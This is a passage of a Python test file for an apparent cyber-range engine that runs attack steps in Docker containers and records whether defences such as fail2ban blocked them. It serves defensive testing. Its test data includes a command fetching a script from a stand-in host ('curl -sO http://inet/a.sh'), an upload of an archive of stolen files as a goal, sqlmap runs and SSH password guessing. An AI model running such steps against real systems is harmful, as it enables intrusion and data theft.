        range_path.load(spec, document, technique(tmp_path, DOWNLOAD), "password-door")

    invalid_goal = named_path(
        ("password-door", [a_step(id="s01")]),
        ("web-door", [a_step(id="s02")]),
    )
    invalid_goal["routes"][1]["goal"] = {"plain": "not reached", "after": "missing", "check": {}}
    with pytest.raises(range_spec.SpecError, match="after names 'missing'"):
        range_path.load(spec, invalid_goal, technique(tmp_path, DOWNLOAD), "password-door")


def test_engine_records_and_executes_only_the_selected_named_route(monkeypatch, tmp_path: Path) -> None:
    plan = load(tmp_path, DOWNLOAD, a_step(id="web01"))
    selected = dataclasses.replace(plan, route="web-door")
    run = engine.Run(range_spec.load(RANGE_ONE), RANGE_ONE.name, tmp_path / "run", None, 0)
    run.plan = selected
    run.manifest["plants"] = {"passed": True}
    executed = {}

    class Executor:
        blind = None

        def __init__(self, actual_run, actual_plan, addresses):
            executed.update(run=actual_run, plan=actual_plan, addresses=addresses)

        def run_path(self) -> None:
            return None

    monkeypatch.setattr(range_path, "Executor", Executor)

    run.run_path()

    assert executed == {"run": run, "plan": selected, "addresses": {}}
    assert run.manifest["path"]["route"] == "web-door"
    assert run.manifest["path"]["planned"] == ["web01"]
    assert run.manifest["path"]["steps"] == []


def test_engine_refuses_a_route_on_a_legacy_spec_before_output_or_docker(
    monkeypatch, tmp_path: Path, capsys
) -> None:
    out = tmp_path / "run"
    document = range_spec.read(RANGE_ONE.read_text(encoding="utf-8"))
    document["path"] = {"steps": [a_step()]}
    legacy = tmp_path / "legacy-range.yaml"
    legacy.write_text(yaml.safe_dump(document, sort_keys=False), encoding="utf-8")

    def no_docker(*arguments, **options):
        raise AssertionError("route selection must be refused before Docker")

    monkeypatch.setattr(engine, "docker", no_docker)

    assert range_spec.load(legacy).routes == ()
    assert engine.run(legacy, out, route="web-door") == engine.EXIT_REFUSED
    assert not out.exists()
    assert "the spec has one unnamed path" in capsys.readouterr().out


def test_the_goal_must_come_after_a_step_of_the_path(tmp_path: Path) -> None:
    goal = {
        "plain": "a file reaches inet",
        "after": "s09",
        "check": {
            "upload": "first",
            "from": "{ip:web@edge}",
            "contains": "a.tar.gz",
            "inner": "b.txt",
            "equals": "build:/etc/b.txt",
        },
    }
    with pytest.raises(range_spec.SpecError, match="after names 's09', which is not a step of the path"):
        load(tmp_path, DOWNLOAD, a_step(), goal=goal)
    goal["after"] = "s01"
    assert load(tmp_path, DOWNLOAD, a_step(), goal=goal).goal.equals == ("build", "/etc/b.txt")


def test_a_matching_upload_goal_names_the_file_whose_digest_selects_the_upload(tmp_path: Path) -> None:
    goal = {
        "plain": "a file reaches inet",
        "after": "s01",
        "check": {
            "upload": "matching",
            "from": "{ip:web@edge}",
            "sha256_equals": "web:/tmp/loot.tar.gz",
            "contains": "a.tar.gz",
            "inner": "b.txt",
            "equals": "build:/etc/b.txt",
        },
    }

    parsed = load(tmp_path, DOWNLOAD, a_step(), goal=goal).goal

    assert parsed.selection == "matching"
    assert parsed.of == ("web", "/tmp/loot.tar.gz")
    assert parsed.equals == ("build", "/etc/b.txt")


def test_the_legacy_goal_constructor_still_defaults_to_the_first_upload() -> None:
    goal = range_path.Goal(
        "a file reaches inet",
        "s01",
        "{ip:web@edge}",
        "a.tar.gz",
        "b.txt",
        ("build", "/etc/b.txt"),
    )

    assert goal.selection == "first"
    assert goal.of is None


def test_a_step_upload_check_can_select_a_matching_upload_without_removing_first(tmp_path: Path) -> None:
    matching = (
        load(
            tmp_path / "matching",
            DOWNLOAD,
            a_step(
                check={
                    "upload": "matching",
                    "from": "{ip:web@edge}",
                    "sha256_equals": "web:/tmp/loot.tar.gz",
                }
            ),
        )
        .steps[0]
        .check
    )
    first = (
        load(
            tmp_path / "first",
            DOWNLOAD,
            a_step(
                check={
                    "upload": "first",
                    "from": "{ip:web@edge}",
                    "sha256_equals": "web:/tmp/loot.tar.gz",
                }
            ),
        )
        .steps[0]
        .check
    )

    assert matching.selection == "matching"
    assert first.selection == "first"


def test_the_step_runs_through_docker_exec_as_its_account_with_the_published_vector_untouched(
    tmp_path: Path,
) -> None:
    step = load(tmp_path, DOWNLOAD, a_step(workdir="/tmp/stage")).steps[0]

    command = range_path.exec_argv("c0ffee", step, "step:s01", step.attack)

    assert command == [
        "docker",
        "exec",
        "--user",
        "webadmin",
        "--workdir",
        "/tmp/stage",
        "--env",
        "HOME=/home/webadmin",
        "--env",
        "USER=webadmin",
        "--env",
        "LOGNAME=webadmin",
        "--env",
        "BLUEFIRE_TAG=step:s01",
        "c0ffee",
        "sh",
        "-c",
        "curl -sO http://inet/a.sh",
    ]
    assert "-i" not in command and "--interactive" not in command
    assert range_path.exec_argv("c0ffee", step, "step:s01", step.attack)[-3:] == list(step.attack)


def test_a_step_as_root_has_roots_home(tmp_path: Path) -> None:
    step = load(
        tmp_path, SCAN, a_step(host="attacker", account="root", args={"host": "web"}, cleanup="none")
    ).steps[0]

    command = range_path.exec_argv("c0ffee", step, "step:s01", step.attack)

    assert command[2:8] == ["--user", "root", "--workdir", "/tmp", "--env", "HOME=/root"]


DOCKER_ERROR = (
    'OCI runtime exec failed: exec failed: unable to start container process: chdir to cwd ("/nope")'
)


@pytest.mark.parametrize(
    ("prereq", "code", "stderr", "check", "stopped", "expected"),
    [
        (True, 0, "", "pass", False, range_path.TOOK_EFFECT),
        (True, 2, "tar: Exiting with failure status", "pass", False, range_path.TOOK_EFFECT),
        (True, 0, "", "fail", False, range_path.NO_EFFECT),
        (True, 127, "sh: 1: wget: not found", "fail", False, range_path.NO_EFFECT),
        (False, None, "", None, False, range_path.NOT_ATTEMPTED),
        (True, 126, DOCKER_ERROR, None, False, range_path.NOT_ATTEMPTED),
        (True, 0, "", "error", False, range_path.INCONCLUSIVE),
        (True, 0, "", None, False, range_path.INCONCLUSIVE),
        (True, None, "", None, True, range_path.INCONCLUSIVE),
        (True, 0, "", "pass", True, range_path.INCONCLUSIVE),
    ],
)
def test_what_happened_follows_the_prereq_the_exit_the_check_and_a_stop(
    prereq: bool, code, stderr: str, check, stopped: bool, expected: str
) -> None:
    assert range_path.happened(prereq, code, stderr, check, stopped)[0] == expected


def test_only_positive_response_proof_changes_an_absent_effect_to_blocked() -> None:
    passed = block_proof.BlockProof(
        "pass",
        "the fresh response denied this attempt",
        ({"raw_ref": "auth.log:41"},),
    )
    failed = block_proof.BlockProof("fail", "no matching response effect")
    uncertain = block_proof.BlockProof("error", "response evidence was malformed")

    assert range_path.happened(True, 5, "", "fail", False, passed) == (
        range_path.BLOCKED,
        passed.basis,
    )
    assert range_path.happened(True, 5, "", "fail", False, failed)[0] == range_path.NO_EFFECT
    assert range_path.happened(True, 5, "", "fail", False, uncertain) == (
        range_path.INCONCLUSIVE,
        uncertain.basis,
    )
    # The same denial-shaped exit without independent response evidence is not a block.
    assert range_path.happened(True, 5, "", "fail", False)[0] == range_path.NO_EFFECT


CONTAINER = "c" * 64
COMMAND = "sh -c curl -sO http://inet/a.sh"
ATTACKER_CONTAINER = "a" * 64


def exec_event(
    action: str,
    exec_id: str,
    nano: int,
    container: str = CONTAINER,
    container_name: str = "bluefire-lab-r1-web",
    **attributes: str,
) -> str:
    """One line of `docker events --format '{{json .}}'` for an exec on a container, as Docker 29 writes it."""

    event = {
        "Type": "container",
        "Action": action,
        "Actor": {
            "ID": container,
            "Attributes": {"execID": exec_id, "name": container_name, **attributes},
        },
        "scope": "local",
        "time": nano // 1_000_000_000,
        "timeNano": nano,
    }
    return json.dumps(event) + "\n"


def test_sqlmap_runs_setup_quiet_stock_tool_post_extraction_then_effect_check(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    spec, document = shop_document()
    step = range_path.load(spec, document, tmp_path / "atomics").steps[0]
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(ATTACKER_CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER}
    launched: list[tuple[str, ...]] = []
    order: list[str] = []

    class Exec:
        returncode = 0

        def __init__(self, command: list[str], *_, **__) -> None:
            inner = tuple(command[command.index(ATTACKER_CONTAINER) + 1 :])
            launched.append(inner)
            order.append("launch")
            number = len(launched)
            start = 1_795_472_122_000_000_000 + number * 1_000_000_000
            watch.feed(
                [
                    exec_event(
                        f"exec_create: {' '.join(inner)}",
                        f"tool-{number}",
                        start - 100,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                    ),
                    exec_event(
                        f"exec_start: {' '.join(inner)}",
                        f"tool-{number}",
                        start,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                    ),
                    exec_event(
                        "exec_die",
                        f"tool-{number}",
                        start + 500_000_000,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                        exitCode="0",
                    ),
                ]
            )

        def poll(self) -> int:
            return 0

    def check(identifier, script, timeout, tag, account="root"):
        order.append("check")
        assert (identifier, script, account) == (
            ATTACKER_CONTAINER,
            sqlmap_step.EFFECT_CHECK_RUN,
            "root",
        )
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    def web_firewall_cursor():
        order.append("window-start")
        return {"offset": 41}

    def web_firewall_finish(cursor):
        assert cursor == {"offset": 41}
        order.append("window-finish")

    def no_web_firewall_proof(*_args, **_kwargs):
        raise AssertionError("a passed effect must not be relabeled as blocked")

    run.execute = check
    run.web_firewall_cursor = web_firewall_cursor
    run.web_firewall_finish = web_firewall_finish
    run.web_firewall_proof = no_web_firewall_proof
    monkeypatch.setattr(range_path.subprocess, "Popen", Exec)
    monkeypatch.setattr(range_path, "GRACE_SECONDS", 0)

    record = range_path.Executor(run, range_path.Plan((step,), None, None, "shop"), {}).step(step)

    assert launched == [step.setup_argv, step.attack, step.post_argv]
    assert order == [
        "launch",
        "window-start",
        "launch",
        "window-finish",
        "launch",
        "check",
    ]
    assert record["tool"] == "sqlmap"
    assert record["argv"] == list(step.published_argv)
    assert record["launch_argv"] == list(step.attack)
    assert record["launcher"] == {"host": "attacker", "account": "root"}
    assert not {"technique", "guid"} & set(record)
    assert record["setup_run"]["exit_code"] == record["post_run"]["exit_code"] == 0
    assert record["time_source"] == "daemon" and record["happened"] == range_path.TOOK_EFFECT
    assert "selected-from-real-csv" not in json.dumps(run.manifest)


def test_web_firewall_window_finishes_when_the_real_attack_launch_raises(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    spec, document = shop_document()
    step = range_path.load(spec, document, tmp_path / "atomics").steps[0]
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(ATTACKER_CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER}
    order: list[str] = []

    def web_firewall_cursor():
        order.append("window-start")
        return {"offset": 41}

    def web_firewall_finish(cursor):
        assert cursor == {"offset": 41}
        order.append("window-finish")

    run.web_firewall_cursor = web_firewall_cursor
    run.web_firewall_finish = web_firewall_finish
    run.web_firewall_proof = lambda *_args, **_kwargs: None
    executor = range_path.Executor(run, range_path.Plan((step,), None, None, "shop"), {})

    def execute_phase(_step, _tag, _argv, _timeout, folder, name):
        order.append(name)
        if name == "attack":
            raise RuntimeError("the real attack launch failed")
        (folder / f"{name}.stdout").write_text("", encoding="utf-8")
        (folder / f"{name}.stderr").write_text("", encoding="utf-8")
        return {
            "exit_code": 0,
            "timed_out": False,
            "stopped": False,
            "stderr": "",
            "started_ns": 1_795_472_122_000_000_000,
            "ended_ns": 1_795_472_122_500_000_000,
            "seconds": 0.5,
            "time_source": "daemon",
        }

    monkeypatch.setattr(executor, "exec", execute_phase)

    with pytest.raises(RuntimeError, match="real attack launch failed"):
        executor.step(step)

    assert order == ["setup", "window-start", "attack", "window-finish"]


@pytest.mark.parametrize(
    ("exit_codes", "expected_launches", "expected_happened", "expected_check"),
    [
        ((1,), 1, range_path.NOT_ATTEMPTED, None),
        ((0, 1), 2, range_path.INCONCLUSIVE, None),
        ((0, 0, 1), 3, range_path.NO_EFFECT, "fail"),
    ],
)
def test_sqlmap_phase_failure_never_runs_a_later_phase_or_the_effect_check(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    exit_codes: tuple[int, ...],
    expected_launches: int,
    expected_happened: str,
    expected_check: str | None,
) -> None:
    spec, document = shop_document()
    step = range_path.load(spec, document, tmp_path / "atomics").steps[0]
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(ATTACKER_CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER}
    remaining = iter(exit_codes)
    launched: list[tuple[str, ...]] = []

    class Exec:
        def __init__(self, command: list[str], *_, **__) -> None:
            self.returncode = next(remaining)
            inner = tuple(command[command.index(ATTACKER_CONTAINER) + 1 :])
            launched.append(inner)
            number = len(launched)
            start = 1_795_472_122_000_000_000 + number * 1_000_000_000
            watch.feed(
                [
                    exec_event(
                        f"exec_create: {' '.join(inner)}",
                        f"tool-failure-{number}",
                        start - 100,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                    ),
                    exec_event(
                        f"exec_start: {' '.join(inner)}",
                        f"tool-failure-{number}",
                        start,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                    ),
                    exec_event(
                        "exec_die",
                        f"tool-failure-{number}",
                        start + 500_000_000,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                        exitCode=str(self.returncode),
                    ),
                ]
            )

        def poll(self) -> int:
            return self.returncode

    def no_check(*_args, **_kwargs):
        raise AssertionError("the effect check must not run after a failed tool phase")

    run.execute = no_check
    monkeypatch.setattr(range_path.subprocess, "Popen", Exec)

    record = range_path.Executor(run, range_path.Plan((step,), None, None, "shop"), {}).step(step)

    assert len(launched) == expected_launches
    assert launched == [step.setup_argv, step.attack, step.post_argv][:expected_launches]
    assert record["happened"] == expected_happened
    assert (record.get("check") or {}).get("result") == expected_check
    assert ("post_run" in record) == (expected_launches == 3)
    assert "selected-from-real-csv" not in json.dumps(run.manifest)


def test_a_timed_out_extractor_is_inconclusive_and_never_runs_the_effect_check(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    spec, document = shop_document()
    step = range_path.load(spec, document, tmp_path / "atomics").steps[0]
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(ATTACKER_CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER}
    executor = range_path.Executor(run, range_path.Plan((step,), None, None, "shop"), {})
    phases: list[str] = []

    def execute_phase(_step, _tag, _argv, _timeout, folder, name):
        phases.append(name)
        (folder / f"{name}.stdout").write_text("", encoding="utf-8")
        (folder / f"{name}.stderr").write_text("", encoding="utf-8")
        timed_out = name == "post"
        return {
            "exit_code": -9 if timed_out else 0,
            "timed_out": timed_out,
            "stopped": False,
            "stderr": "",
            "started_ns": 1_795_472_122_000_000_000,
            "ended_ns": 1_795_472_122_500_000_000,
            "seconds": 0.5,
            "time_source": "daemon",
        }

    def no_check(*_args, **_kwargs):
        raise AssertionError("the effect check must not run after the extractor timed out")

    monkeypatch.setattr(executor, "exec", execute_phase)
    run.execute = no_check

    record = executor.step(step)

    assert phases == ["setup", "attack", "post"]
    assert record["post_run"]["timed_out"] is True
    assert record["check"] == {
        "result": "error",
        "parts": [{"kind": "tool_post", "result": "error"}],
    }
    assert record["happened"] == range_path.INCONCLUSIVE


def test_a_tool_step_without_effect_prevents_the_remaining_credential_dependent_path(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    spec, document = shop_document()
    tool = range_path.load(spec, document, tmp_path / "atomics").steps[0]
    later = SimpleNamespace(
        id="t02",
        tool=None,
        cleanup="none",
        transport=SimpleNamespace(credential=SimpleNamespace(kind="password", from_step="t01")),
    )
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    goal = range_path.Goal("the dependent path finishes", "t02", "", "", "", ("", ""))
    executor = range_path.Executor(run, range_path.Plan((tool, later), goal, None, "shop"), {})
    called: list[str] = []

    def step(current):
        called.append(current.id)
        record = {"id": current.id, "happened": range_path.NO_EFFECT}
        executor.record["steps"].append(record)
        return record

    monkeypatch.setattr(executor, "step", step)

    executor.run_path()

    assert called == ["t01"]
    assert executor.record["steps"] == [{"id": "t01", "happened": range_path.NO_EFFECT}]
    assert executor.record["notes"][-1] == (
        "Step t02 and the remaining path were not attempted because published tool step t01 did not produce "
        "its declared credential."
    )
    assert executor.record["goal"] == {
        "plain": "the dependent path finishes",
        "after": "t02",
        "passed": None,
        "why": "not checked because published tool step t01 did not produce its credential",
    }


ACCEPTED_LINES = (
    "2026-12-01T18:36:11.760640+00:00 web sshd[1847]: "
    "Failed password for webadmin from 10.20.0.2 port 44886 ssh2\n"
    "2026-12-01T18:36:11.945287+00:00 web sshd[1849]: "
    "Accepted password for webadmin from 10.20.0.2 port 44894 ssh2\n"
)


def run_after_guessing(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    happened: str,
    log: str = ACCEPTED_LINES,
    selected: int = 0,
):
    """A guessing step, then a step that logs in with the pair it found, as the path runs them."""

    route = transport.SshTransport(
        "attacker",
        "web",
        "webadmin",
        transport.Credential("password-list", "/tmp/credstuffuserpass.txt", "s01"),
    )
    s01 = SimpleNamespace(id="s01", tool=None, cleanup="none", transport=None)
    s02 = SimpleNamespace(id="s02", tool=None, cleanup="none", transport=route)
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.update({ATTACKER_CONTAINER, CONTAINER})
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER, "web": CONTAINER}
    commands: list[tuple[str, str, str]] = []

    def execute(identifier, script, _timeout, tag):
        commands.append((identifier, script, tag))
        if identifier == CONTAINER:
            return SimpleNamespace(stdout=log, stderr="", returncode=0)
        return SimpleNamespace(stdout="", stderr="the password list has no entry", returncode=selected)

    run.execute = execute
    goal = range_path.Goal("the path finishes", "s02", "", "", "", ("", ""))
    executor = range_path.Executor(
        run,
        range_path.Plan((s01, s02), goal, None),
        {"attacker": {"edge": "10.20.0.2"}, "web": {"edge": "10.20.0.4", "inside": "10.30.0.4"}},
    )

    def step(current):
        record = {"id": current.id, "happened": happened if current.id == "s01" else range_path.TOOK_EFFECT}
        executor.record["steps"].append(record)
        return record

    def reached(selected_goal=None):
        executor.record["goal"] = {"passed": True}

    monkeypatch.setattr(executor, "step", step)
    monkeypatch.setattr(executor, "goal", reached)
    executor.run_path()
    return executor.record, commands, route


def test_the_steps_after_a_guessing_step_log_in_with_the_pair_webs_own_log_shows_it_found(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    record, commands, route = run_after_guessing(tmp_path, monkeypatch, range_path.TOOK_EFFECT)

    assert [step["id"] for step in record["steps"]] == ["s01", "s02"]
    # First web's own log is read for the attacker's address, then the list's entry is kept on attacker.
    assert commands == [
        (CONTAINER, transport.accepted_probe("10.20.0.2"), "engine:found:s01"),
        (ATTACKER_CONTAINER, transport.select_script(route, 2), "engine:found:s01"),
    ]
    assert record["steps"][0]["found"] == {
        "list": "/tmp/credstuffuserpass.txt",
        "read_from": "web:/var/log/auth.log",
        "account": "webadmin",
        "entry": 2,
        "refused_before": 1,
        "accepted": ACCEPTED_LINES.splitlines()[1],
        "password_file": "/run/bluefire/found-s01-webadmin.password",
    }
    assert record["goal"] == {"passed": True}


@pytest.mark.parametrize(
    ("happened", "log", "selected", "read"),
    [
        (range_path.NO_EFFECT, ACCEPTED_LINES, 0, 0),
        (range_path.INCONCLUSIVE, ACCEPTED_LINES, 0, 0),
        (range_path.TOOK_EFFECT, ACCEPTED_LINES + ACCEPTED_LINES, 0, 1),
        (range_path.TOOK_EFFECT, ACCEPTED_LINES, 67, 2),
    ],
    ids=["no-effect", "inconclusive", "two-accepted-logins", "entry-not-in-the-list"],
)
def test_without_a_found_pair_the_later_steps_are_not_attempted_and_nothing_is_guessed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, happened: str, log: str, selected: int, read: int
) -> None:
    record, commands, _ = run_after_guessing(tmp_path, monkeypatch, happened, log, selected)

    assert [step["id"] for step in record["steps"]] == ["s01"]
    assert len(commands) == read
    assert ("error" in record["steps"][0].get("found", {})) is (read > 0)
    assert record["notes"][-1] == (
        "Step s02 and the remaining path were not attempted because guessing step s01 did not produce "
        "its declared credential."
    )
    assert record["goal"] == {
        "plain": "the path finishes",
        "after": "s02",
        "passed": None,
        "why": "not checked because guessing step s01 did not produce its credential",
    }


@pytest.mark.parametrize(
    ("t01_happened", "executed", "goal_passed"),
    [
        (range_path.TOOK_EFFECT, ["s01", "s02", "t01", "t02"], True),
        (range_path.BLOCKED, ["s01", "s02", "t01"], None),
    ],
)
def test_a_proved_block_follows_only_its_declared_edge_and_switches_the_active_goal(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    t01_happened: str,
    executed: list[str],
    goal_passed: bool | None,
) -> None:
    def fake_step(step_id: str) -> SimpleNamespace:
        return SimpleNamespace(id=step_id, tool=None, cleanup="none", transport=None)

    s01, s02, s03 = (fake_step(step_id) for step_id in ("s01", "s02", "s03"))
    t01, t02 = (fake_step(step_id) for step_id in ("t01", "t02"))
    ssh_goal = range_path.Goal("ssh goal", "s03", "", "", "", ("web", "/tmp/ssh"))
    shop_goal = range_path.Goal("shop goal", "t02", "", "", "", ("web", "/tmp/shop"))
    ssh = range_path.RoutePlan("ssh", (s01, s02, s03), ssh_goal)
    shop = range_path.RoutePlan("shop", (t01, t02), shop_goal)
    plan = range_path.Plan(
        ssh.steps,
        ssh.goal,
        None,
        "ssh",
        (ssh, shop),
        (range_spec.PathEdge("s02", "blocked", "t01", "ssh", "shop"),),
    )
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.manifest["path"].update(route="ssh", planned=["s01", "s02", "s03"])
    executor = range_path.Executor(run, plan, {})
    outcomes = {
        "s01": range_path.TOOK_EFFECT,
        "s02": range_path.BLOCKED,
        "t01": t01_happened,
        "t02": range_path.TOOK_EFFECT,
    }
    goals: list[str] = []

    def execute(current: SimpleNamespace) -> dict:
        record = {"id": current.id, "happened": outcomes[current.id]}
        executor.record["steps"].append(record)
        return record

    def goal(selected: range_path.Goal | None = None) -> dict:
        assert selected is not None
        goals.append(selected.plain)
        result = {"plain": selected.plain, "after": selected.after, "passed": True}
        executor.record["goal"] = result
        return result

    monkeypatch.setattr(executor, "step", execute)
    monkeypatch.setattr(executor, "goal", goal)

    executor.run_path()

    assert [record["id"] for record in executor.record["steps"]] == executed
    assert executor.record["planned"] == ["s01", "s02", "t01", "t02"]
    assert executor.record["steps"][1]["turn"] == {"outcome": "blocked", "to_step": "t01"}
    assert executor.record["turns"] == [
        {
            "from_step": "s02",
            "outcome": "blocked",
            "to_step": "t01",
            "from_route": "ssh",
            "to_route": "shop",
        }
    ]
    assert "s03" not in executed
    assert goals == (["shop goal"] if goal_passed else [])
    assert executor.record["goal"]["passed"] is goal_passed
    if goal_passed is None:
        assert executor.record["goal"]["after"] == "t02"
        assert "step t01 was blocked by a proved response" in executor.record["goal"]["why"]
    assert executor.record.get("stopped") is None


def test_fail2ban_turn_reaches_http_then_terminal_t02_ban_leaves_goal_unchecked(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def fake_step(step_id: str) -> SimpleNamespace:
        return SimpleNamespace(id=step_id, tool=None, cleanup="none", transport=None)

    s01, s02 = (fake_step(step_id) for step_id in ("s01", "s02"))
    t01, t02, t03 = (fake_step(step_id) for step_id in ("t01", "t02", "t03"))
    ssh_goal = range_path.Goal("ssh goal", "s02", "", "", "", ("web", "/tmp/ssh"))
    shop_goal = range_path.Goal("shop goal", "t03", "", "", "", ("web", "/tmp/shop"))
    ssh = range_path.RoutePlan("ssh", (s01, s02), ssh_goal)
    shop = range_path.RoutePlan("shop", (t01, t02, t03), shop_goal)
    plan = range_path.Plan(
        ssh.steps,
        ssh.goal,
        None,
        "ssh",
        (ssh, shop),
        (range_spec.PathEdge("s01", "blocked", "t01", "ssh", "shop"),),
    )
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.manifest["path"].update(route="ssh", planned=["s01", "s02"])
    executor = range_path.Executor(run, plan, {})
    outcomes = {
        "s01": range_path.BLOCKED,
        "t01": range_path.TOOK_EFFECT,
        "t02": range_path.BLOCKED,
    }

    def execute(current: SimpleNamespace) -> dict:
        record = {"id": current.id, "happened": outcomes[current.id]}
        if record["happened"] == range_path.BLOCKED:
            record["block"] = {
                "response": "fail2ban-sshd",
                "result": "pass",
                "basis": "fresh runtime proof",
                "evidence": [{"response_id": "fail2ban-sshd"}],
            }
        executor.record["steps"].append(record)
        return record

    monkeypatch.setattr(executor, "step", execute)

    executor.run_path()

    assert [record["id"] for record in executor.record["steps"]] == ["s01", "t01", "t02"]
    assert executor.record["planned"] == ["s01", "t01", "t02", "t03"]
    assert executor.record["turns"] == [
        {
            "from_step": "s01",
            "outcome": "blocked",
            "to_step": "t01",
            "from_route": "ssh",
            "to_route": "shop",
        }
    ]
    assert executor.record["steps"][1]["happened"] == range_path.TOOK_EFFECT
    assert executor.record["steps"][2]["block"]["response"] == "fail2ban-sshd"
    assert executor.record["goal"] == {
        "plain": "shop goal",
        "after": "t03",
        "passed": None,
        "why": "not checked because step t02 was blocked by a proved response",
    }
    assert executor.record.get("stopped") is None


def test_shop_t09_prerequisite_block_is_terminal_and_does_not_run_t10(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def fake_step(step_id: str) -> SimpleNamespace:
        return SimpleNamespace(id=step_id, tool=None, cleanup="none", transport=None, blocked_by=None)

    t01, t08, t09, t10 = (fake_step(step_id) for step_id in ("t01", "t08", "t09", "t10"))
    goal = range_path.Goal("shop goal", "t10", "", "", "", ("web", "/tmp/shop"))
    shop = range_path.RoutePlan("shop", (t01, t08, t09, t10), goal)
    plan = range_path.Plan(shop.steps, shop.goal, None, "shop", (shop,), ())
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.manifest["path"].update(route="shop", planned=["t01", "t08", "t09", "t10"])
    executor = range_path.Executor(run, plan, {})
    outcomes = {
        "t01": range_path.TOOK_EFFECT,
        "t08": range_path.TOOK_EFFECT,
        "t09": range_path.BLOCKED,
    }

    def execute(current: SimpleNamespace) -> dict:
        record = {"id": current.id, "happened": outcomes[current.id]}
        if current.id == "t09":
            record["prereq_passed"] = False
            record["block"] = {
                "response": "fail2ban-sshd",
                "result": "pass",
                "basis": "fresh prerequisite proof",
                "evidence": [{"response_id": "fail2ban-sshd"}],
            }
        executor.record["steps"].append(record)
        return record

    monkeypatch.setattr(executor, "step", execute)

    executor.run_path()

    assert [record["id"] for record in executor.record["steps"]] == ["t01", "t08", "t09"]
    assert executor.record["steps"][-1]["block"]["response"] == "fail2ban-sshd"
    assert executor.record["goal"] == {
        "plain": "shop goal",
        "after": "t10",
        "passed": None,
        "why": "not checked because step t09 was blocked by a proved response",
    }
    assert executor.record.get("stopped") is None


def test_unproved_fail2ban_prerequisite_failure_stops_before_the_next_step(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    t09 = SimpleNamespace(
        id="t09",
        tool=None,
        cleanup="none",
        transport=None,
        blocked_by="fail2ban-sshd",
    )
    t10 = SimpleNamespace(id="t10", tool=None, cleanup="none", transport=None, blocked_by=None)
    goal = range_path.Goal("shop goal", "t10", "", "", "", ("web", "/tmp/shop"))
    shop = range_path.RoutePlan("shop", (t09, t10), goal)
    plan = range_path.Plan(shop.steps, shop.goal, None, "shop", (shop,), ())
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.manifest["path"].update(route="shop", planned=["t09", "t10"])
    executor = range_path.Executor(run, plan, {})

    def execute(current: SimpleNamespace) -> dict:
        assert current.id == "t09"
        record = {
            "id": "t09",
            "happened": range_path.INCONCLUSIVE,
            "prereq_passed": False,
            "exit_code": 255,
            "why": "no positive proof",
        }
        executor.record["steps"].append(record)
        return record

    monkeypatch.setattr(executor, "step", execute)

    executor.run_path()

    assert [record["id"] for record in executor.record["steps"]] == ["t09"]
    assert executor.record["goal"] == {
        "plain": "shop goal",
        "after": "t10",
        "passed": None,
        "why": "not checked because step t09's SSH prerequisite failed without a proved response block",
    }


def test_a_transported_steps_published_commands_exec_only_on_its_attacker_launcher(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    step = transported_step(tmp_path)
    assert step.transport is not None
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.update({ATTACKER_CONTAINER, CONTAINER})
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER, "web": CONTAINER}
    launched: list[list[str]] = []

    class Exec:
        returncode = 0

        def __init__(self, command: list[str], *_, **__) -> None:
            launched.append(command)
